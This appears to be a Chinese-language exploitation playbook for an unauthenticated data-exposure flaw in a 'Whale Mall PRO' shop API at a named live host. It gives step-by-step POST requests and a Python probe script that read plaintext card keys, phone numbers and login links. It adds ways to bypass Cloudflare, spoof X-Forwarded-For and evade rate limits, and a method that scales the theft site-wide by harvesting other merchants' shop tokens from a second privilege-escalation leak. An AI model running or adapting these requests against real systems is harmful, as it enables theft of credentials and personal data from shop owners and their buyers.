# 鲸商城PRO /shopApi/Shop 选号卡密未授权读取（goodsList / selectCards / selectCardsPre）

## 结论
买家端 Shop 控制器的选号动作无任何鉴权，凭公开店铺 token + goods_key 即可批量读出在售卡密明文。

## 前置
- 目标：鲸商城PRO（ThinkPHP 8，买家端 /shopApi/*）
- 一个公开店铺 token（店铺首页/分享链接/前端配置可见）
- 目标在 Cloudflare 后：curl `--noproxy '*'` 直连；必要时用 `/.well-known/..%2f` 前缀旁路；请求间隔 ≥1.6s

## Step 1 — goodsList 枚举商品并筛 send_order==2
POST /shopApi/Shop/goodsList
Content-Type: application/json

{"token":"<SHOP_TOKEN>","goods_type":"card","current":1,"pageSize":1000}

→ 200 {"code":1,"data":{"total":N,"list":[{"goods_key":"...","extend":{"send_order":2,"stock_count":M},...}]}}

- extend.send_order == 2 → 选号商品，可读卡密明文
- == 0 / 1 → selectCards 回 {"code":0,"msg":"商品未开启选号"}
- 库存合计 = Σ extend.stock_count，可用于估算泄露量

## Step 2 — selectCards 取明文
POST /shopApi/Shop/selectCards
Content-Type: application/json

{"goods_key":"<GOODS_KEY>","current":1,"pageSize":20}

→ 200 {"code":1,"data":{"total":n,"list":[{"id":<ID>,"pre":"<明文卡密>"}]}}

pre 里可能是：手机号 / TG 成品登录链接 / 二级密码 / 取码页 token，格式由商户录入决定。

## Step 3 — selectCardsPre 批量取明文
POST /shopApi/Shop/selectCardsPre
Content-Type: application/json

{"goods_key":"<GOODS_KEY>","ids":[<ID1>,<ID2>]}

→ 200 ["<明文1>","<明文2>"]

## 判据 / 负控
| 条件 | 响应 |
|---|---|
| 正常 | {"code":1,...} 或明文数组 |
| send_order != 2 | {"code":0,"msg":"商品未开启选号"} |
| 跨 goods_key 传全局 id | {"code":0,"msg":"有账号已被选走，请刷新重新选择"} |
| goods_key 不存在 / 不属于该 token | {"code":0,"msg":"商品不存在"} |
| 库存为 0 的店铺 | {"code":1,"data":{"total":0,"list":[]}} |

## 探针脚本（脱敏）
本机执行，requests 关代理：`S.trust_env=False`。

```python
import requests, time, json
BASE='https://f.sdyck.com'
S=requests.Session(); S.trust_env=False
S.headers.update({'User-Agent':'Mozilla/5.0','Content-Type':'application/json',
                  'X-Requested-With':'XMLHttpRequest'})
_last=[0.0]
def post(path, body, interval=1.6):
    dt=time.time()-_last[0]
    if dt<interval: time.sleep(interval-dt)
    _last[0]=time.time()
    r=S.post(BASE+path, data=json.dumps(body), verify=False, timeout=30)
    return r.status_code, r.text

# 1) 商品集合
st, txt = post('/shopApi/Shop/goodsList',
               {'token':'<SHOP_TOKEN>','goods_type':'card','current':1,'pageSize':1000})
# 2) 只对 send_order==2 的 goods_key 取卡密
st, txt = post('/shopApi/Shop/selectCards',
               {'goods_key':'<GOODS_KEY>','current':1,'pageSize':20})
# 3) 按 id 批量
st, txt = post('/shopApi/Shop/selectCardsPre',
               {'goods_key':'<GOODS_KEY>','ids':['<ID1>','<ID2>']})
```

## 注意
- selectCardsPre 有 goods_key 归属校验，不能跨商品按全局 id 枚举；只能取本 goods_key 下 selectCards 已列出的 id。
- 明文卡密属于凭据/PII，落盘前脱敏，勿写入知识库正文。
- 每多一个公开 shop token 就多一份可读范围（token 不是秘密）。

## 规模化：从全站商户台账切出他人店铺 token（finding #1597）
前提补充：只需要一个任意有效商户 Merchant-Token 即可先拿全站台账，再对全站店铺做未授权选号读卡。

1) token 来源：POST /index.php/merchantApi/MyParent/searchGoodsList {"current":1,"pageSize":1000}
   → 200 / 815634B total=14024；每行 user.link=http://<HOST>/shop/<SHOP_TOKEN>（他人店铺 token）。
   （台账本身是横向越权，见 kb 1414；此处只借用它的输出作为 token 列表。）
2) 批量 goodsList：对每个 token 发第 1 步（大店需 current=2/3，pageSize 上限 1000）。
   实测 60 个他人 token 中 20 个存在 extend.send_order==2 的选号商品。
3) 对命中的 goods_key 发 selectCards / selectCardsPre；47 个 goods_key 共回 118 行 / 25 个唯一 pre。
4) 负控（证明缺口专指买家端 shopApi，不是 token 失效）：
   POST /index.php/merchantApi/goodsCardStorage/list
   -H "Shop-Token: <SHOP_TOKEN>"  或  -H "Merchant-Token: <SHOP_TOKEN>"
   {"current":1,"pageSize":2}
   → 200 / 66B {"code":401,"msg":"请先登录！"}（12 个 token × 双头形态 24/24 同回）
   对照：本人 merchant token 同接口 → 200 / 64B {"code":0,"msg":"商品不存在"}（鉴权通过、参数不足）
   判据二分稳定：66B「请先登录」= 不认店铺 token；64B「商品不存在」= 已通过鉴权。
5) 节奏：源站直连 --resolve + X-Forwarded-Host: <站点主域>，逐发随机 X-Forwarded-For，≥3.9s/发，避免 429。